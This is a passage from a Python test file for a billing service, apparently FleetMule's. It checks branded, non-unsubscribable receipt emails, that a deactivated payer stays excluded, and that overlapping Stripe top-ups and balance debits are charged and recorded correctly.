        # The blank Carrier cell is sized exactly like its own header.
        carrier_width = re.search(r"<th class='' width='([^']+)'>Carrier<", items)
        assert carrier_width, "Carrier header is missing its width"
        assert f"<td class='' width='{carrier_width.group(1)}'></td>" in items


class TestReceiptEmailContent:
    """EMAIL-DELIV-C: the receipt email is rendered through the branded layout."""

    async def test_receipt_email_is_branded_and_unsubscribable_false(
        self, db: AsyncSession, test_user
    ):
        from src.services import billing_service

        topup = Topup(
            user_id=test_user.id,
            amount_cents=12345,
            status=TopupStatus.succeeded,
            receipt_number="FM-RCPT-0001",
        )
        await topup.save(db)

        mock_email = MagicMock()
        mock_email.get_inbox = MagicMock(return_value="notifications@fleetmule.com")
        mock_email._send_email_raw = MagicMock(return_value=True)

        with (
            patch(
                "src.services.billing_service.receipt_service.build_receipt_pdf",
                return_value=b"%PDF-fake",
            ),
            patch(
                "src.services.billing_service.get_s3_service",
                return_value=MagicMock(upload_file=MagicMock(return_value=True)),
            ),
            patch(
                "src.services.billing_service.get_email_service",
                return_value=mock_email,
            ),
        ):
            await billing_service.generate_and_deliver_receipt(db, topup)

        assert mock_email._send_email_raw.call_count == 1
        call_kwargs = mock_email._send_email_raw.call_args.kwargs
        assert call_kwargs["to"] == test_user.email

        # Branded wrapper + text alternative reach the provider, the original
        # copy (amount, receipt number) survives verbatim, and a receipt is
        # transactional-critical — never unsubscribable.
        assert BRANDED_FOOTER_MARKER in call_kwargs["html"]
        assert "$123.45" in call_kwargs["html"]
        assert "FM-RCPT-0001" in call_kwargs["html"]
        assert call_kwargs["text"]
        assert "$123.45" in call_kwargs["text"]
        assert call_kwargs["unsubscribable"] is False
        # The attachment path is untouched by the wrapper migration.
        assert call_kwargs["attachments"][0]["filename"] == "FM-RCPT-0001.pdf"

    async def test_a_deactivated_payer_is_not_added_back(
        self, db: AsyncSession, test_user
    ):
        """ENG-1096: core leaves a deactivated owner out of the manager list;
        this caller must not put them back."""
        from src.services import billing_service

        test_user.is_active = False
        await test_user.save(db)
        topup = Topup(
            user_id=test_user.id,
            amount_cents=500,
            status=TopupStatus.succeeded,
            receipt_number="FM-RCPT-0002",
        )
        await topup.save(db)

        mock_email = MagicMock()
        mock_email.get_inbox = MagicMock(return_value="notifications@fleetmule.com")
        mock_email._send_email_raw = MagicMock(return_value=True)

        with (
            patch(
                "src.services.billing_service.receipt_service.build_receipt_pdf",
                return_value=b"%PDF-fake",
            ),
            patch(
                "src.services.billing_service.get_s3_service",
                return_value=MagicMock(upload_file=MagicMock(return_value=True)),
            ),
            patch(
                "src.services.billing_service.get_email_service",
                return_value=mock_email,
            ),
            patch(
                "src.services.billing_service.balance_service.billing_manager_users",
                AsyncMock(return_value=[]),
            ) as managers,
        ):
            await billing_service.generate_and_deliver_receipt(db, topup)

        managers.assert_awaited_once_with(ANY, test_user.id)
        mock_email._send_email_raw.assert_not_called()


class _SlowStripe:
    """A Stripe stand-in whose charge takes a moment, like a real confirm does.

    The pause is where a second request gets in: ``create_payment_intent`` runs
    in a worker thread, so the event loop is free while it sleeps.
    """

    configured = True

    def __init__(self):
        self.charged: list[int] = []

    def get_payment_method(self, pm_id):
        return {"brand": "visa", "last4": "4242"}

    def create_payment_intent(self, *, amount_cents, metadata, **kwargs):
        import time

        time.sleep(0.4)
        self.charged.append(amount_cents)
        return _FakeIntent(f"pi_slow_{metadata['topup_id']}")


class TestTopUpsAtTheSameMoment:
    """ENG-1121: requests that overlap at Stripe, each on its own session.

    The shared ``db`` fixture is one session, which cannot show this bug: it
    takes a request that still holds the account it read before the charge while
    another session commits.  These tests call the endpoint function directly,
    on a small file database with one session per request.
    """

    @pytest.fixture()
    async def sessions(self, tmp_path, monkeypatch):
        from fleetmule_core.models.billing import LedgerEntry, UserBillingAccount
        from fleetmule_core.models.delinquency import DelinquencyStep
        from fleetmule_core.models.subscription import ClientDiscount
        from fleetmule_core.services.billing import delinquency_service
        from sqlalchemy.ext.asyncio import create_async_engine
        from sqlmodel import SQLModel

        from src.workers.tasks import topup_receipt

        # The whole schema takes most of a minute to write to a file; these are
        # the tables a top-up and a screening debit touch.
        tables = [
            User.__table__,
            Client.__table__,
            UserBillingAccount.__table__,
            LedgerEntry.__table__,
            Topup.__table__,
            DelinquencyStep.__table__,
            ClientDiscount.__table__,
        ]
        engine = create_async_engine(f"sqlite+aiosqlite:///{tmp_path / 'billing.db'}")
        async with engine.begin() as conn:
            await conn.run_sync(
                lambda sync_conn: SQLModel.metadata.create_all(sync_conn, tables=tables)
            )
        monkeypatch.setattr(
            topup_receipt.send_topup_receipt, "delay", lambda *a, **k: None
        )

        def make() -> AsyncSession:
            return AsyncSession(engine, expire_on_commit=False)

        async with make() as setup:
            setup.add(User(id=1, email="owner@example.com", first_name="Owner"))
            setup.add(User(id=2, email="manager@example.com", first_name="Manager"))
            await setup.commit()
            setup.add(
                UserBillingAccount(
                    user_id=1, balance_cents=0, stripe_customer_id="cus_owner"
                )
            )
            await setup.commit()
            # Production has the delinquency flow seeded long before any top-up.
            await delinquency_service.get_or_seed_flow(setup)

        yield make
        await engine.dispose()

    async def _topup(self, make, *, amount: int, actor_id: int, delay: float = 0.0):
        import asyncio

        from fastapi import HTTPException

        from src.api.v1.endpoints import billing as billing_ep
        from src.schemas.billing import TopupCreate

        await asyncio.sleep(delay)
        async with make() as db:
            owner = await User.find(db, 1)
            actor = await User.find(db, actor_id)
            try:
                read = await billing_ep.create_topup(
                    TopupCreate(amount_cents=amount, payment_method_id="pm_card"),
                    owner,
                    actor,
                    db,
                )
            except HTTPException as exc:
                return exc.status_code
            return read.status

    async def _balance_and_ledger(self, make):
        from fleetmule_core.models.billing import LedgerEntry, UserBillingAccount

        async with make() as db:
            balance = (
                await db.exec(
                    select(UserBillingAccount.balance_cents).where(
                        UserBillingAccount.user_id == 1
                    )
                )
            ).one()
            amounts = (
                await db.exec(
                    select(LedgerEntry.amount_cents)
                    .where(LedgerEntry.user_id == 1)
                    .order_by(LedgerEntry.id)
                )
            ).all()
        return balance, list(amounts)

    async def test_second_top_up_is_refused_and_the_card_is_charged_once(
        self, sessions, monkeypatch
    ):
        import asyncio

        fake = _SlowStripe()
        _patch_stripe(monkeypatch, fake)

        results = await asyncio.gather(
            self._topup(sessions, amount=50_000, actor_id=1),
            # The billing manager submits while the owner's charge is at Stripe.
            self._topup(sessions, amount=30_000, actor_id=2, delay=0.15),
        )

        assert results == [TopupStatus.succeeded, 409]
        assert fake.charged == [50_000]
        balance, amounts = await self._balance_and_ledger(sessions)
        assert amounts == [50_000]
        assert balance == 50_000

    async def test_a_debit_during_the_charge_is_not_written_over(
        self, sessions, monkeypatch
    ):
        import asyncio

        fake = _SlowStripe()
        _patch_stripe(monkeypatch, fake)

        async def screening_debit():
            await asyncio.sleep(0.15)
            async with sessions() as db:
                await balance_service.debit(
                    db,
                    1,
                    1995,
                    entry_type=LedgerEntryType.mvr,
                    description="MVR screening (TX)",
                    reference="order-1",
                )

        await asyncio.gather(
            self._topup(sessions, amount=50_000, actor_id=1), screening_debit()
        )

        balance, amounts = await self._balance_and_ledger(sessions)
        assert amounts == [-1995, 50_000]
        assert balance == sum(amounts) == 48_005
